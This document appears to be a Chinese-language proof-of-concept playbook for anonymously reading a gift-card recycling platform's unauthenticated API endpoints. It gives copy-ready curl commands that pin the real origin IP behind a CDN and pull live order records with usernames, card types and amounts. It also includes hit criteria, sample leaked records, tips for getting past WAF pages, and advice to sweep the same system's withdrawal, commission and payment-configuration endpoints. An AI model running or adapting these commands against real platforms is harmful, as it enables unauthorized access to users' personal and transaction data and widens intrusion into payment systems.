# 卡券回收平台 api 子域 /api/index/* 匿名读取（POC）

## 一、指纹与前置
- 后端 ThinkPHP6，路由形如 `/api/<Controller>/<action>`；业务接口挂独立 API 子域 `api.<主域>`。
- 首页是 SPA，直接打根域往往只拿到外壳；业务数据只在 `api.<主域>` 返回 JSON。
- **DNS 若被 fake-ip / 代理劫持**（解析到 198.18.x.x 之类），必须拿到 CDN/回源真实 IP 并 `--resolve` 钉住，否则 25s 超时或 502。
 取真实 IP：`curl -sS -x http://127.0.0.1:7891 'https://dns.google/resolve?name=api.<主域>&type=A'`
 （走 CNAME 到 CDN，取最终 A 记录；本例 CNAME→*.target121.example.com→203.0.113.161）
- 无账号、无 Cookie、无 Token，只读 GET。

## 二、复现命令
```bash
DOMAIN=api.target120.example.com
IP=203.0.113.161 # 用上面的 dns.google 查询换成目标的真实回源 IP
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'
C="curl -sS --max-time 25 -x http://127.0.0.1:7891 --resolve $DOMAIN:443:$IP -H User-Agent:$UA"

# 1) 订单总数（业务量旁证）
$C "https://$DOMAIN/api/index/getOrderCount"
# 2) 随机 20 条真实订单：id/username/name(卡种)/money(面值)/add_time
$C "https://$DOMAIN/api/index/getRandomList"
# 3) 用户协议全文（含运营主体，用于定归属方）
$C "https://$DOMAIN/api/index/getAgreement" -o agreement.json
wc -c agreement.json; grep -o '某某科技有限责任公司' agreement.json | head -1

# 4) 对照组（必须 401，证明鉴权层存在、属漏挂而非全站裸奔）
$C "https://$DOMAIN/api/user/withdrawRecord"
$C "https://$DOMAIN/api/user/withdrawFeeConfig"
$C "https://$DOMAIN/api/user/getUserInfo"
```
> 本机若没代理可去掉 `-x ...`；若目标不在大陆可 `--noproxy '*'`。
> 注意 `-H "User-Agent: $UA"` 这种带空格引号写法在 for 循环里易被拆坏报 `Bad hostname`，直接整体 `$C` 变量引用即可。

## 三、命中判据（三条：数据非空 + 对照 401 + 反缓存）
1. `getOrderCount` → `{"code":200,...,"data":{"total":<正整数>}}`
2. `getRandomList` → `{"code":200,..."data":[{id,username,name,money,add_time}, ...]}`，20 条且含真实用户名/卡种/面值
3. `getAgreement` → `{"code":200,"data":{"agreements":{"service_agreement":"<p>..."}}}`，体量约 150KB+
4. **对照组**：`/api/user/withdrawRecord`、`/api/user/withdrawFeeConfig`、`/api/user/getUserInfo` 全部
 `401 {"code":401,"message":"请先授权登录","errCode":40301}`。若对照组也 200 同体 → 改判为全站无鉴权或拦截层伪造。
5. **反缓存**：加一个随机 `Authorization: Bearer x` 再请求，仍返回同一类业务数据；多次请求 `getRandomList` 若 id/username 变化 → 真实动态数据，排除 CDN 缓存页。

## 四、实测结果（2026-11-09，经 7891 代理钉 203.0.113.161）
- getOrderCount：`{"code":200,"message":"获取成功","data":{"total":2931}}`
- getRandomList：20 条，例如
 `{"id":3248,"username":"Jingyu","name":"中百超市购物卡","money":"100.00","add_time":"2026-04-23 11:21:28"}`
 `{"id":1208,"username":"13800138000","name":"天虹生活券包（分期乐）","money":"1000.00","add_time":"2025-07-01 12:13:14"}`
- getAgreement：约 154KB 协议全文，明文含运营主体名称与注册地。
- 对照组三个 user 接口均 401 / errCode 40301。

## 五、同平台扩散面
同一套礼品卡回收系统（ThinkPHP，同 `/api/<Controller>/<action>` 风格）在其它控制器也出现过同类漏挂，
纯 index/* 只是最小面。拿到本指纹后建议按**只读列表类**方法扫一遍（如 Danmaku 类 controllers 的
`withdrawals/commissions/distributors`、`Distribution/paymentConfig` 等），但——
- 只 GET 列表/配置，**不要碰 delete/update/audit 等写语义路径**；
- 每条都要配同站 401 对照组，避免把全站裸奔当结论；
- 别把「接口 200」当「资金已吐」，资金面要以真实到账为准（本平台实测仅到只读披露，未打通出款下发）。

## 六、失败排查
| 现象 | 原因/处理 |
|-|-|
| 25s 超时 / 000 | 走了代理但 DNS 仍 fake-ip，没钉真实 IP。改用 dns.google 取真实 IP 再 `--resolve` |
| 502 / 返回 SPA 首页 | Host/SNI 与回源不符，或打到了根域而非 `api.` 子域 |
| `{"code":401}` | 打错了方法（如 user/*），确认是 index/* 只读方法；或目标已补鉴权 |
| `curl: (3) URL rejected: Bad hostname` | `-H "User-Agent: $UA"` 在循环/未加引号时被拆词，改用变量整体引用 + 不加引号包裹带空格值 |
| `data: []` | getRandomList 正常应 20 条；若空可能被抽稀或接口下线 |
| 返回 HTML 主体 | 命中 WAF/CDN 拦截页，补浏览器 UA、降速 |
